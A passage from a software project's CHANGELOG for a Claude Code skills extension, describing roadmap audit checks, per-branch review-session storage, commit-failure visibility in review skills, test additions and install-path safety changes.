**doc-type.ts inbox always-block:** `DOC_TYPE_MISMATCH` findings with checkbox-density ≥ 0.50 outside `TODOS.md` are now always-blocked — the `suggestionFor` function short-circuits before destination resolution and emits `Suggested: review and move (no automated suggestion — inbox content typically wants merge, not rename)`. A checkbox-heavy markdown file outside `TODOS.md` is almost always a second inbox needing merge/import, not a rename, so `git mv` would be the wrong tool. The legacy `inboxDestination` resolver is removed as dead code; design-mismatch findings (mermaid/plantuml outside `docs/designs/`) keep the existing `git mv` suggestion behavior with `mkdir -p` prefix when the parent is missing.

**Shared infra:** `shellQuote` is hoisted from `doc-type.ts` to `src/audit/lib/shell-quote.ts` so `doc-location.ts`'s new `Suggested:` lines and `doc-type.ts`'s existing suggestions share a single quoting implementation. POSIX single-quote semantics (`'\''` close-escape-reopen for embedded quotes) plus the `--` end-of-options sentinel on `git mv` defend against malicious filenames at copy-paste time. Track 5A codex ship review caught the unquoted-shell-meta P0; Track 8A codex review caught the duplicate-implementation risk when adding the second consumer.

**Tests:** new `tests/checks-doc-location.test.ts` (6 unit tests pinning the CLAUDE.md gate's fire/no-fire cases including chezmoi-style `docsClaude && !docsDir`); `tests/checks-doc-type.test.ts` inbox describe block rewritten as 4 always-block tests + short-circuit test asserting collision detection never runs for inbox findings; `tests/skill-protocols.test.ts` gains 5 new required-token assertions locking the load-bearing strings in skills/roadmap.md (`Layout Scaffolding`, `git rev-parse --is-inside-work-tree`, `git ls-files --error-unmatch --`, the inbox always-block reason text, idempotent re-run wording). Two new snapshot fixtures: `tests/roadmap-audit/docs-dir-absent-with-claude/` exercises the CLAUDE.md-gated docs/-absent finding; `tests/roadmap-audit/taxonomy-both-exist/` exercises the precedence wording end-to-end. Existing fixtures: `doc-location-bad/expected.txt` gains 3 `Suggested:` lines (mechanical); `doc-type-mismatch/expected.txt` shows the new inbox always-block wording.

**Process notes:** Track shipped after a full CEO review (HOLD SCOPE) plus eng review plus two codex outside-voice passes. The CEO codex round reshaped the original scope (binary subcommand + JSON contract + contract test + ~150 LOC TS) into the skill-prose-only shape (~110 LOC) by reframing the problem as "consume existing audit output" rather than "invent a parallel JSON channel for findings that already render as suggestions." The eng codex round caught 5 more issues — 3 of which (silent overwrite on plain-mv, missing Suggested lines in doc-location, mkdir-prefix trigger miss) were fixed in this PR before ship; 2 (CLAUDE.md gate too broad for non-gstack repos, symlink scaffold defense-in-depth) deferred as `[review:track-8a]` TODOs.

## [0.19.2.0] - 2026-05-12

### Changed: Surface `git commit` failure output in review skills (Track 7A)

`/full-review`, `/pair-review`, and `/review-apparatus` previously swallowed any non-zero exit from `git commit` as "nothing to commit, that's fine — continue." That silently hid pre-commit hook rejections, missing `user.email`, detached-HEAD refusal, GPG signing failures, and merge-conflict markers. Downstream state (parked-bug `FIXED` status, fix commit hashes, TODOS commits) was reported as landed when the commit actually failed.

Each of the 7 commit sites now captures combined stdout+stderr into `_OUT` and echoes it on non-zero exit so the failure becomes visible to the LLM consumer instead of being hidden. The pattern matches gstack core's bar (gstack itself has no equivalent safeguard) — minimum-viable visibility without overengineering.

At the 4 pair-review fix/checkpoint sites (`:455`, `:470`, `:633`, `:636`), the pattern additionally halts the bash block with `exit 1` on real failure (distinguished from the expected clean-tree case at checkpoints via a `nothing to commit` sniff). Surrounding prose explicitly instructs the LLM to STOP and not record stale commit hashes or mark bugs as `FIXED` when the commit failed. This closes the specific data-integrity bug Track 7A was named for: the adversarial review surfaced that visibility alone wasn't enough — downstream "record-and-mark-FIXED" semantics in the pair-review fix flow still needed an explicit halt.

The 3 TODOS-commit sites (`full-review.md:619`, `review-apparatus.md:351`, `pair-review.md:669`) keep the visibility-only pattern — they have no downstream state-recording that would corrupt under failure.

Surgical scope decision driven by the parent-project calibration: gstack itself uses bare `git commit -m "..."` everywhere. Building rigorous escalation in gstack-extend that gstack doesn't have was scoped down to "match parent's bar, plus halt where the data-loss class actually bites."

ROADMAP line ref `skills/full-review.md:498` was stale (actual `:619`) — fixed.

### Removed: `tests/fixtures/skill-prose-corpus/` (and CLAUDE.md convention)

Track 4C (v0.18.11.0) shipped a 4-fixture corpus of skill **output** prose (`/roadmap` reassessment, `/test-plan` extraction, `/pair-review` test list, plus a shallow-control negative example) and a CLAUDE.md convention telling Claude to score changed skill prose against it in-session whenever `skills/*.md` was edited.

Removing the corpus + the convention. Reasons surfaced during Track 7A's eng review:

- The corpus models skill OUTPUT prose (what skills generate when invoked), but the convention fires on any edit to a SKILL.md file, which is skill SOURCE prose (instructions Claude reads). Different genre entirely — comparing a 3-line bash explanation to a 4KB reassessment proposal is apples-to-oranges.
- Parent gstack has no equivalent corpus or convention. Building rigorous prose-scoring in gstack-extend that gstack doesn't have was the same calibration miss as the original Track 7A spec.
- Zero executable consumers: no judge, no automated test, no script. The convention was purely manual and rarely matched the change genre when it fired.

Deletes: `tests/fixtures/skill-prose-corpus/{1-roadmap-reassessment,2-test-plan-extraction,3-pair-review-test-list,4-shallow-control}.md`. CLAUDE.md prose-corpus paragraph dropped. ROADMAP.md Phase 1 end-state + Track 4C entry annotated with the removal. PROGRESS.md Group 4 summary updated. Historical records left intact (the v0.18.11.0 CHANGELOG entry, the `docs/designs/group-4-replan.md` design doc, archives) so the audit trail survives.

Tests: 972/0 pass on the final diff. `tests/fixtures/extractor-corpus/` (separate concept, real harness via `scripts/score-extractor.ts`) and `tests/fixtures/source-tag-hash-corpus.json` (real unit test fixture) intentionally left alone.

## [0.19.1.0] - 2026-05-11

### Added: `/pair-review` supports concurrent sessions across branches

Until now, `pair-review` state was keyed only by project slug — one `session.yaml` per project at `~/.gstack/projects/<slug>/pair-review/`. Two Conductor workspaces (or two machines) running `/pair-review` on different branches would trample each other: whichever ran second auto-archived the other's session via the stale-branch guard added in v0.19.0.1.

State is now keyed by branch. The active session for a given branch lives at `~/.gstack/projects/<slug>/pair-review/branches/<sanitized-branch>/{session.yaml, groups/, parked-bugs.md, report.md}`. `deploy.md` stays at the project level — the deploy recipe is branch-agnostic. Per-branch archives live under `~/.gstack/projects/<slug>/pair-review/archives/<sanitized-branch>-<ts>/`. Multiple branches now have independent slots; the stale-branch guards from v0.19.0.1 are dead code and have been removed.

**Helper**: `bin/lib/session-paths.sh` gains an optional `<branch>` argument on `session_dir` and `session_archive_dir`, plus a new `session_sanitize_branch` helper (converts `/` to `--`, strips chars outside `[a-zA-Z0-9._-]`, returns `unknown-branch` if the input is empty or fully stripped). Skills that want per-branch slots opt in by passing the branch; full-review and roadmap-proposals continue to omit it (single project-level slot, unchanged behavior).

**Legacy state**: existing top-level `session.yaml`/`groups/`/`parked-bugs.md` won't be picked up by the new code paths — they'll be ignored, and a fresh per-branch session will start on the next `/pair-review`. The old data is preserved in place; recover it by moving the files into `<projects-root>/<slug>/pair-review/branches/<sanitized-branch>/` (replace `/` in the branch name with `--`). No migration ships with this release.

**`/test-plan`** updates: Phase 4's prior-session harvester now walks `<PR_PROJECT_DIR>/branches/*` (active sessions across every branch) and `<PR_PROJECT_DIR>/archives/*` (per-branch archives) instead of the legacy `<slug>/pair-review-archived-*` siblings. Phase 7 writes the build's session state into the integration branch's per-branch dir.

**Tests**: `tests/skill-protocols.test.ts` swaps the stale-branch drift-lock for a per-branch path drift-lock that asserts `session_dir pair-review "$BRANCH"`, `PROJECT_DIR=$(session_dir pair-review)`, and archives-with-branch-arg. `tests/lib-session-paths.test.ts` gains 8 new tests covering the branch-arg form, sanitizer behavior, and unsafe-input stripping. `tests/test-plan-e2e.test.ts` fixture paths updated to the new layout.

## [0.19.0.1] - 2026-05-10

### Fixed: `/pair-review` no longer offers to resume sessions from a different branch

`pair-review` state is project-scoped (one `session.yaml` per project), but `session.yaml` stores the `branch:` it was started on. Until now, both entry points that could offer a session for resume — the Active Session Guard on Init and Phase 3 Step 1 on Resume/Status — read `session.yaml` without checking that the stored branch matched the current branch, so a session abandoned on an old branch got offered for resume on a new branch.

Both entry points now run a stale-branch guard before any "resume?" prompt: if `session.yaml`'s `branch:` differs from the current branch, the session is auto-archived to a timestamped sibling directory (via `session_archive_dir pair-review "$TS"`) and the skill proceeds as if no session existed. Data is preserved — the user can recover an archived session by branching back and inspecting `~/.gstack/projects/<slug>/pair-review-archived-<ts>/`.

Added a drift-lock test (`tests/skill-protocols.test.ts → pair-review stale-branch guard`) that asserts both sections contain the guard text, the canonical awk parse for the stored branch, and the `session_archive_dir` call. Future edits cannot silently drop the guard from one side.

## [0.19.0.0] - 2026-05-10

### Changed (breaking): `/roadmap-new` cut over to `/roadmap`; v1 grammar dropped (Track 6D)

The v2 state-section model graduates from preview. `skills/roadmap-new.md` is renamed to `skills/roadmap.md` (the existing v1 skill is replaced wholesale), and v1 grammar is no longer accepted by the audit — `STATE_SECTIONS` now emits `MIGRATION_NEEDED: fail` (was `warn`) when a ROADMAP.md has no state sections. First `/roadmap` run on an existing v1 project will refuse to proceed without regenerating into the four state sections (`## In Progress` / `## Current Plan` / `## Future` / `## Shipped`); the regeneration preserves the Shipped region and re-emits everything else from inputs.

**Removed v1 audit primitives**, now unconditional/dropped:

- `serialize` and `hasPreflight` fields on `GroupInfo`. The `_serialize: true_` parsing block, the `**Pre-flight**` subsection parser, and the post-parse implicit-dep generation for serialized groups are gone. Sequential file work belongs in different Groups (or merged into one Track); shared-infra-before-parallel work belongs in a small earlier Group, not a sub-section of the same Group.
- The `if (hasV2Grammar)` gate around the intra-Group dep ban, PR-split ban, and Hotfix invariants in `src/audit/checks/structure.ts`. These are now unconditional structural checks.
- The Pre-flight-in-single-Track-Group warning from `src/audit/checks/style-lint.ts` (item 4).
- The `SERIALIZED_GROUPS:` note and `trackDependsOn(...)` dep-skip from `src/audit/checks/collisions.ts`. With the intra-Group dep ban now unconditional, there are no deps to skip.
- The `if (!hasV2Grammar)` skip path from `src/audit/checks/future.ts` — Future is now always validated.
- `PREFLIGHT_RE` regexes and the `'preflight'` section state from `src/audit/checks/task-list.ts` and `src/audit/checks/structural-fitness.ts`.
- The exported `trackDependsOn` helper from `src/audit/parsers/roadmap.ts` (no remaining callers after the collisions.ts strip).
- `bin/roadmap-revise` (split-track helper). The v2 regenerate-whole flow uses direct file writes; helper is unreachable.
- `lib/state.ts` `detectStateRegions()` simplification: any of the four state sections now triggers `kind: 'v2'` (previously `## Future` alone was treated as v1 to avoid ambiguity with v1 `## Future` content).
- Test fixture `tests/roadmap-audit/preflight-single-track/` (purely v1 Pre-flight test). All other v1-grammar fixtures gain a `## Current Plan` heading so `STATE_SECTIONS` passes; their underlying Group/Track shape exercises checks that still apply.

**Setup, tests, and docs:**

- `setup` SKILLS array drops `roadmap-new`. `tests/update.test.ts` `REAL_SETUP_SKILLS` constant updated. "Installed N skills" assertions updated 6 → 5.
- `tests/parsers-roadmap.test.ts` drops the `trackDependsOn` import and its 4-test describe block.
- `tests/skill-protocols.test.ts` drops the `BLOCK_ROADMAP_FAST_PATH` verbatim block (the v1 fast-path output `Plan looks current. No changes.` no longer exists; the v2 model regenerates on every substantive run).
- 5 mock `GroupInfo` fixtures (`tests/check-phases.test.ts`, `tests/check-group-deps.test.ts`, `tests/check-phase-invariants.test.ts`, `tests/lib-in-flight.test.ts`, `tests/helpers/audit-ctx.ts`) drop the `serialize: false` / `hasPreflight: false` fields.
- 27 `expected.txt` snapshots regenerated mechanically (`STATE_SECTIONS: warn` → `pass`, `FUTURE: skip` → `pass`).
- `docs/designs/roadmap-v2-migration-plan.md` deleted (this PR completed the migration).
- `docs/designs/roadmap-v2-state-model.md` retained as the living spec for the model.
- `docs/ROADMAP.md`: Group 6 Tracks 6A and 6C marked `✓ Shipped` inline; new Track 6D records this cutover.

**Known stale corpus item:** `tests/fixtures/skill-prose-corpus/1-roadmap-reassessment.md` was calibrated on v1 surgical-reassessment voice. It still works as clarity/completeness/actionability calibration but no longer reflects the regeneration-shaped output the new skill produces. Will be regenerated from a real `/roadmap` run when one is captured.

**Consumer migration:** projects with v1 ROADMAP.md (managua, bolt, etc.) hit `MIGRATION_NEEDED: fail` on first `/roadmap` invocation after upgrading and must regenerate to v2 grammar before any other audit work proceeds. This repo's own `docs/ROADMAP.md` is already v2 and audits clean.

## [0.18.19.0] - 2026-05-10

### Changed: STALENESS section renamed to VERSION_TAG_STALENESS + STATUS bug fix (Track 6A)

`/roadmap` audit now emits `## VERSION_TAG_STALENESS` instead of `## STALENESS`. The check only ever fired on items with explicit `(shipped vN.N.N)` annotations — broader recency lives in the `signals.git_inferred_freshness` field of `--scan-state`. The old name read as "is the plan stale?" when it actually meant "is a version-tagged completed item still in the active plan?" — the rename closes a dogfood-noted misread that `STALENESS: pass` settled the freshness question.

The check's STATUS also flipped from `fail` → `warn`. Skill prose has always classified this section as advisory (alongside TAXONOMY, SIZE_LABEL_MISMATCH); the code returning `fail` was elevating it to blocker rollups against the documented contract. Reconciled in the same PR as the rename.

### Changed (breaking, internal): scan-state JSON key renamed

`signals.staleness_fail` → `signals.version_tag_staleness_fail` in `bin/roadmap-audit --scan-state` output. Atomic rename — no deprecation window. Internal contract: the only known consumer is the `/roadmap` skill dispatcher (`skills/roadmap.md`), which is updated in the same PR. A new schema-pinning assertion in `tests/audit-cli-contract.test.ts` guards against future renames going silent on either side.

Internals also renamed: `src/audit/checks/staleness.ts` → `version-tag-staleness.ts`, `runCheckStaleness` → `runCheckVersionTagStaleness`. Skill prose updated in both `skills/roadmap.md` (5 refs + clarifier + drive-by `PARALLELIZABLE_FUTURE` → `FUTURE` typo fix) and `skills/roadmap-new.md` (2 refs).

### Added: Direct unit tests for `check_phases`, `check_phase_invariants`, `check_vocab_lint` (Track 6A)

Three new test files (`tests/check-phases.test.ts`, `tests/check-phase-invariants.test.ts`, `tests/check-vocab-lint.test.ts`) pin each branch of these state-machine checks. Snapshot fixtures still cover the end-to-end pipeline; these unit tests pinpoint a state-machine regression to a single rule instead of cascading across 8 fixtures.

New `tests/helpers/audit-ctx.ts` extracts the `makeCtx`/`stubGit` builders previously inlined in `tests/check-staleness.test.ts` (now `check-version-tag-staleness.test.ts`). Override-based factory pattern: every required AuditCtx field has a default, callers pass only what they exercise. Saves the next AuditCtx-shape change from a 3-site update.

## [0.18.18.0] - 2026-05-10

### Added: Track 6B — Track 5A test follow-ups

Closes two test-coverage gaps surfaced during /ship of v0.18.14.0.

- **Post-upgrade path-1 resolution integration test** in `tests/update.test.ts`. New opt-in fixture variant `createFixtureRepoWithRealSetup` copies the real `setup` + `bin/lib/install-safety.sh` + empty placeholder skill `.md` files into a fixture repo so `update-run`'s post-pull `setup` invocation actually rebuilds `~/.claude/skills/{name}/SKILL.md` symlinks. Four assertions after `update-run` completes: `UPGRADE_OK` fires, path-1 holds a symlink, the symlink target resolves into the fixture (not ROOT — proves no developer-home leakage), and the CP#3 readlink-chain probe yields `$_EXTEND_ROOT` = fixture root. Bash probe runs with scoped `env: { HOME, PATH }` only (no `process.env` spread) and `cwd: homeDir`, so the test cannot pass for the wrong reason via inherited developer env or a stale workspace-local `.claude/` directory. Probe also asserts exit 0 + non-empty stdout to defend against the failure mode where `set -u` + command substitution silently produces an empty `$_SKILL_SRC`.

- **Doc-type math boundary tests** in `tests/checks-doc-type.test.ts`. Five new tests pin the heuristic at its actual decision boundaries: empty file (0 content lines, skip), 4 content lines all checkboxes (under `MIN_CONTENT_LINES`, skip), density 0.4 (4/10, below `>=` 0.5 threshold, skip), density 0.5 EXACTLY (5/10, fires per `>=`), density 0.6 (6/10, fires). Fixtures use 10-line content so 4/10·5/10·6/10 land at the 0.4·0.5·0.6 boundary cleanly — a 5-line denominator can only produce {0, 0.2, 0.4, 0.6, 0.8, 1.0}, which misses 0.5 entirely.

### Changed: cache-clear assertions in update-run happy-path test now seeded

The existing happy-path test now pre-seeds `last-update-check` and `update-snoozed` in `stateDir` before invoking `update-run`, then asserts both files are removed. Previously the implicit `existsSync(...).toBe(false)` would have passed even if `update-run` did nothing (the files never existed to begin with).

### Changed: plantuml fence test pins `mkdir -p` prefix

The existing plantuml-fence design-mismatch test now asserts `mkdir -p 'docs/designs' && ` appears in the suggestion. Previously the test only matched the destination filename, so removing the `mkdir -p` branch from `suggestionFor` would have left the test green.

## [0.18.17.0] - 2026-05-10

### Added: `/roadmap-new` Group/Track ID-renames mapping at apply time

When `/roadmap-new` regenerates and renumbers (old Group 7→6, old Group 12 splitting into 13/14/15, etc.), the apply summary and commit message body now include a one-table mapping of every renamed Group/Track that kept its title. Closes the cognitive gap where users anchored on volatile IDs ("I was working on Track 9A") had to re-derive the new ID manually.

New helper at `src/audit/lib/renames-diff.ts` — three pure functions: `parseEntities` extracts `(id, kind, title)` tuples from any ROADMAP.md, `computeRenames` matches by exact normalized title (whitespace-collapsed, lowercased, with `Hotfix:` prefix and `✓ Shipped (vX.Y.Z)` suffix stripped) and emits same-title-different-ID pairs, `formatRenamesTable` renders the markdown table. Group and Track namespaces are kept separate — a Group titled "Foo" doesn't match a Track titled "Foo". 15 unit tests in `tests/lib-renames-diff.test.ts` cover normalization, parsing across heading depths, namespace separation, ✓ Shipped suffix changes, and multi-rename scenarios.

### Changed: ROADMAP.md migrated to v2 state-section grammar

The first dogfood run of `/roadmap-new` on this repo's own ROADMAP. Phase 1 (Groups 1–4) and Group 5 (Install Pipeline) preserved verbatim under `## Shipped` with frozen IDs. Upcoming plan regenerated from scratch driven by the file-collision matrix: 10 Groups, 14 Tracks, with the four skill-trim Tracks (14A–14D) running fully in parallel. TODOS.md inbox drained — three legacy bullet entries reformatted: 2 `[ship]` follow-up tests promoted into a new parallel Track 6B; 1 `[ceo-review]` Project Bootstrapping item promoted into Groups 8 + 9 (split because audit-init-subcommand and the gstack-extend-init wrapper have a hard serial dep).

### Changed: `/roadmap-new` skill refactor — cut overhead from dogfood feedback

After the first end-to-end run, three layers of overhead got cut from the skill prose:

- **Step 2 fast-path predicate deleted.** Predicate was so narrow (audit clean + empty inbox + no freshness + no prompt cue + already-v2) that it almost never fired. Always regenerate; the no-op proposal handles the clean case naturally without dedicated bypass.
- **Top-of-run Phase-context hint branches deleted.** Pre-shipping context lines that printed when a Phase was in flight or closing. `/ship` owns version recommendations — `/roadmap-new` doesn't predict.
- **`--scan-state` invocation removed from Step 1.** The JSON envelope drove zero decisions in the first dogfood run; intent parsing belongs in the LLM. v1 `/roadmap` keeps using `--scan-state` (helper preserved in `src/audit/cli.ts`); v2 reads audit + TODOS + git directly.

### Changed: `/roadmap-new` Step 5 PROGRESS.md flow honors documentation taxonomy

Replaces direct row-write with detect-staleness → AskUserQuestion → optional scoped general-purpose subagent appends rows from CHANGELOG. Project taxonomy assigns PROGRESS.md content to `/document-release`; `/roadmap-new` only owns structure. The new flow respects that boundary without invoking the full `/document-release` skill (which has broader scope and would clash with the inbox drain `/roadmap-new` just performed).

### Fixed: restore `--scan-state` after Codex caught v1 `/roadmap` regression

Initial Track 6C cut deleted `--scan-state` from `src/audit/cli.ts` based on the dogfood finding that `/roadmap-new` doesn't use it. Codex adversarial review caught that v1 `/roadmap` (skills/roadmap.md:80) STILL invokes `--scan-state` and parses the JSON output. Removing the helper would have silently broken v1: the flag would parse as a positional repo-root argument and the JSON read would corrupt v1's intent/signal extraction. Restored `runScanState`, `computeGitInferredFreshness`, intent helpers, dispatch, two scan-state fixtures, cli-contract test assertions, and the audit-invariants filter. v2 `/roadmap-new` skill prose still doesn't invoke the helper.

## [0.18.16.2] - 2026-05-10

### Changed: `/roadmap-new` makes file collisions drive Group structure, not validate it after

Step 3 of `/roadmap-new` now decomposes work into draft Tracks with `_touches:_`
footprints **before** assigning them to Groups. The pairwise file-set
intersection of those footprints becomes the grouping primitive: pairs with
empty intersection may co-Group, pairs with non-empty intersection must merge
into one Track or land in different Groups with a dep edge. Group naming and
themes decorate the resulting parallel-safety partition, not the other way
around.

The audit's COLLISIONS check (Step 4) is reframed as a drift safety net rather
than the primary parallel-safety check. A failure there now signals that the
matrix step was skipped or human edits introduced a collision, instead of being
the first place collisions get detected.

Prior behavior asked the LLM to "remember" parallel-safety while structuring,
then audited after writing — which let v1 "5 Tracks in Group N" parade as
parallel when 4 of them actually chained on shared files. The new ordering
forces the right outcome at structuring time.

Spec doc (`docs/designs/roadmap-v2-state-model.md`) is unchanged — it defines
the Group contract (set-disjoint touches), and the construction order belongs
in the skill prose.

## [0.18.16.1] - 2026-05-10

### Changed: `## Shipped` moves to the document tail in `/roadmap-new`

Section order in v2 ROADMAP.md flips from
`Shipped → In Progress → Current Plan → Future` to
`In Progress → Current Plan → Future → Shipped`. The active plan now sits at
the top of ROADMAP.md, and shipped history sinks to the tail — readers don't
scroll past completed work to see what's happening now and next.

The `STATE_SECTIONS` audit check enforces the new order. Existing v2 roadmaps
written under v0.18.16.0 will fail the order check until rerun through
`/roadmap-new`, which regenerates the full document in the new layout. v1
roadmaps (no state sections) are unaffected — they continue to emit
`MIGRATION_NEEDED: warn` only.

The Shipped grammar itself is unchanged: per-Track bullets with frozen IDs and
versions stay (they're the canonical Track-ID → version map the regenerator
anchors on, and CHANGELOG/PROGRESS don't carry that detail per Track).

## [0.18.16.0] - 2026-05-10

### Added: `/roadmap-new` skill (v2 preview, ships alongside `/roadmap`)

A new roadmap skill built around lifecycle-state sections and whole-plan
regeneration. Ships as `/roadmap-new` so the v1 `/roadmap` keeps working
unchanged — preview the new model on real projects, then migrate when ready.

The v2 model addresses four recurring pain points in v1:

- **Defer-by-default → one-by-one fallback.** v1 mass-recommended deferral when
  inbox items didn't fit existing Groups, then asked placement per item when
  the user pushed back. v2 regenerates the upcoming plan as one document — no
  per-item placement loop, no deferral batch. The whole plan is volatile each
  run.
- **Hotfix subsection misuse.** v1 routed any inbox item source-tagged to a
  shipped Group into that Group's `**Hotfix**` subsection, regardless of
  whether it was a real regression. v2 makes Hotfix a Group title prefix
  (`Hotfix:`) with single-Track invariants and a queue-jumping rule —
  deferred scope is just normal Current Plan work.
- **Sizing failure.** v1 Tracks routinely declared "Ship as N PRs" inline,
  evading the 300-LOC cap until CEO review caught it. v2 audit bans the PR-
  split language outright and treats the cap as a hard rule: 1 Track = 1 PR,
  always.
- **Illusory parallelization.** v1 audit's collision check skipped Track pairs
  joined by `_Depends on:_`, so a Group with 5 chained Tracks could parade as
  parallel-safe. v2 forbids intra-Group `_Depends on:_` between Tracks — if
  work needs serialization on shared files, it's either one Track or in
  different Groups.

### Added: state-section grammar

ROADMAP.md is organized at the top level by lifecycle state:

```
## Shipped         — completed work, IDs frozen forever
## In Progress     — Phase/Group mid-flight (some shipped Tracks, some not)
## Current Plan    — definitely doing this
## Future          — flat bullets only, not committed to
```

Tracks have no separate "in progress" state (they're 1 PR each; the branch-
open → PR-merge window is short). Groups/Phases are in-progress when at least
one Track has shipped and at least one hasn't.

### Added: regenerate-the-plan reassessment

Each `/roadmap-new` run treats the upcoming plan (`## In Progress` +
`## Current Plan` + `## Future`) as volatile and emits a complete new block
from inputs (TODOS.md inbox, git activity, leftover non-shipped work).
Shipped IDs are frozen; everything else can be renumbered. The proposal
artifact is the entire upcoming plan, reviewed as one document.

### Added: deferral protocol for `/plan-ceo-review` and `/plan-eng-review`

When in-scope work is cut from a Track during plan review, the deferred items
land in `TODOS.md ## Unprocessed` with `[plan-ceo-review:track=<id>,
defer=true]` or `[plan-eng-review:track=<id>,defer=true]` source tags. The
next `/roadmap-new` run picks them up and decides placement holistically.
Source-tag routing matrix updated so `defer=true` items KEEP automatically
and review findings without `defer=true` PROMPT.

### Added: `state-sections` and `future` audit checks

- `STATE_SECTIONS` validates the four state sections appear in the right order
  and at most once each. Emits `MIGRATION_NEEDED: warn` on v1-grammar input
  (advisory, non-blocking).
- `FUTURE` enforces that `## Future` contains only flat bullets in v2
  grammar — no Phase/Group/Track structure, no `_touches:_`, no sizing.
- v2-only enforcement (intra-Group `_Depends on:_` ban, "N PRs" language ban,
  Hotfix invariants) is gated on detected v2 grammar so v1 roadmaps stay
  byte-stable under `/roadmap`.

### Added: `docs/designs/roadmap-v2-state-model.md` and migration plan

Full grammar specification, primitive rules, ID stability, deferral protocol,
and out-of-scope future work. `roadmap-v2-migration-plan.md` is a 12-step
recipe for promoting `/roadmap-new` to `/roadmap` and retiring v1 once the
preview is proven.

### Removed: `parallelizable-future` audit check

Replaced by the simpler `FUTURE` check. v1 used to surface Future tracks
eligible for promotion to current Groups; v2 treats Future as flat bullets
only, so the lookup primitive doesn't apply.

## [0.18.15.0] - 2026-05-07

### Persist session state outside the Conductor workspace

`/pair-review`, `/full-review`, and `/roadmap` previously wrote session state
to `<workspace>/.context/<skill>/`. Conductor archives the workspace when work
merges to main, taking that state with it — so `/pair-review`'s advertised
"cross-machine resume" silently broke at the worst time (mid-test, post-merge,
across handoffs). Same latent bug in `/full-review` (multi-day triage) and
`/roadmap` (proposal audit trail).

Session state now lives at
`${GSTACK_STATE_ROOT:-$HOME/.gstack}/projects/<slug>/<skill>/`, mirroring
gstack core's `/context-save` checkpoints/ pattern. Survives Conductor
workspace archival; per-machine durable (cross-machine layer is delivered by
a separate multi-machine sync tool, not this PR).

#### Added: `bin/lib/session-paths.sh`

Sourced bash helper exposing two echoing functions (matches `effort.sh`'s
idiom):

- `session_dir <skill>` → `${GSTACK_STATE_ROOT:-$HOME/.gstack}/projects/<slug>/<skill>`
- `session_archive_dir <skill> <ts>` → same with `-archived-<ts>` suffix

Slug resolution mirrors `~/.claude/skills/gstack/bin/gstack-slug` exactly:
try the binary, fall back to `basename "$PWD"` sanitized to `[a-zA-Z0-9._-]`.
Outside a git repo, slug becomes the cwd basename — never errors. A final
guard returns `unknown-project` if the basename is fully stripped.

`tests/lib-session-paths.test.ts` covers `session_dir`, `session_archive_dir`,
the `GSTACK_STATE_ROOT` override, the basename PWD fallback, character
sanitization, the `unknown-project` sentinel, and empty-arg errors. Pattern
matches `tests/lib-install-safety.test.ts`.

#### Changed: skill paths

- `skills/pair-review.md`: every `.context/pair-review/` reference replaced
  with `<SESSION_DIR>` (resolved via the helper). Active Session Guard's `mv`
  uses `session_archive_dir`. Path Resolution section added near the top of
  State Management explaining the bash block to run before any state-touching
  phase.
- `skills/full-review.md`: same treatment with `<SESSION_DIR>` resolved via
  `session_dir full-review`.
- `skills/roadmap.md`: proposal artifact moved from
  `.context/roadmap/proposal-{ts}.md` to `<PROPOSAL_DIR>/proposal-{ts}.md`
  where `<PROPOSAL_DIR>` = `~/.gstack/projects/<slug>/roadmap-proposals/`
  (flat, mirrors gstack's `checkpoints/` shape rather than nested
  `roadmap/proposals/`).
- `skills/test-plan.md`: Phase 4 (prior pair-review consumption) and Phase 7
  (state handoff) now write into pair-review's durable session dir. Archived
  sibling scan walks `${PROJECT_DIR}/pair-review-archived-*` rather than
  `.context/pair-review-archived-*`.
- `skills/review-apparatus.md`: detection probes for an existing pair-review
  session use `$(session_dir pair-review)/` rather than `.context/pair-review/`.

#### Migration

None. Sole-user repo; nothing to migrate. `.context/<skill>/` directories in
existing workspaces will be abandoned with the workspace at archival, which
is the same behavior the user already expected — they just couldn't get to
the state from a new workspace.

#### Tests

- New: `tests/lib-session-paths.test.ts` (10 tests).
- Updated: `tests/test-plan-e2e.test.ts` — fixture paths under
  `.gstack/projects/<fixture>/pair-review/` rather than `.context/pair-review/`.
  Behavior unchanged; fixtures now mirror production shape.
- Updated: `tests/skill-protocols.test.ts`:
  - `BLOCK_ROADMAP_PROPOSAL_PATH` now asserts `<PROPOSAL_DIR>/proposal-{ts}.md`.
  - New drift-lock describe: every affected skill must source
    `bin/lib/session-paths.sh`, must call `session_dir <name>` with the
    expected name, and must NOT contain a `.context/<skill>/` literal.

Full suite: 892 pass, 0 fail.

#### Removed

- `.context/` from `.gitignore` (nothing writes there anymore).

---

## [0.18.14.0] - 2026-05-06

### Track 5A — Install pipeline polish

Closes the v0.16.0 known-limitation gap where `--skills-dir <custom>` shipped
working symlink installs but skill preambles silently no-op'd helper
resolution. The fix was NOT to extend the env-var/RC-file hack the original
spec proposed, but to mirror gstack core's actual behavior: skill preambles
probe `~/.claude/skills/{name}/SKILL.md` then `.claude/skills/{name}/SKILL.md`
and stop. Anything beyond those two paths is unsupported.

#### Breaking change: `--skills-dir` retired for install

Running `./setup --skills-dir <path>` (without `--uninstall`) now exits 1 with
a migration message. Skill preambles only discover symlinks at the two probed
paths above, so symlinks at custom paths were never load-bearing — the v0.16.0
flag shipped a misleading capability. The flag is preserved ONLY when paired
with `--uninstall` as a one-way escape hatch for cleaning up v0.16.0-era
custom installs:

```sh
./setup --skills-dir <old-custom-dir> --uninstall
```

If you never used `--skills-dir`, this changes nothing for you.

#### Added: skill preamble path-2 fallthrough (vendored install support)

All 5 skill preambles (`pair-review`, `roadmap`, `full-review`,
`review-apparatus`, `test-plan`) now probe `~/.claude/skills/{name}/SKILL.md`
first, falling back to `.claude/skills/{name}/SKILL.md` (project-local
vendored install) on miss:

```bash
_SKILL_SRC=$(readlink ~/.claude/skills/{name}/SKILL.md 2>/dev/null \
           || readlink .claude/skills/{name}/SKILL.md 2>/dev/null)
```

Vendored installs at `<project-root>/.claude/skills/{name}/SKILL.md` MUST be
absolute symlinks for the `dirname dirname readlink` chain to resolve
`$_EXTEND_ROOT` correctly. `setup`'s install loop already creates absolute
symlinks (`SCRIPT_DIR` resolves via `pwd -P`). Manual relative-symlink drops
will silently fail — same constraint gstack core has.

`tests/skill-protocols.test.ts` now asserts the path-2 fallthrough line is
present in all 5 skill preambles, locking against future drift.

`skills/test-plan.md`'s Phase 8 inline-Read of `pair-review.md` was updated
to use the same two-path probe so vendored installs work end-to-end.

#### Added: install-time symlink hardening (defense in depth)

Two layers of new safety checks in `setup`:

1. **Install root** (`bin/lib/install-safety.sh:is_safe_install_path`) —
   resolves `$SKILLS_DIR` (or its nearest existing ancestor) and refuses
   install if the resolved target is foreign-owned (numeric uid mismatch),
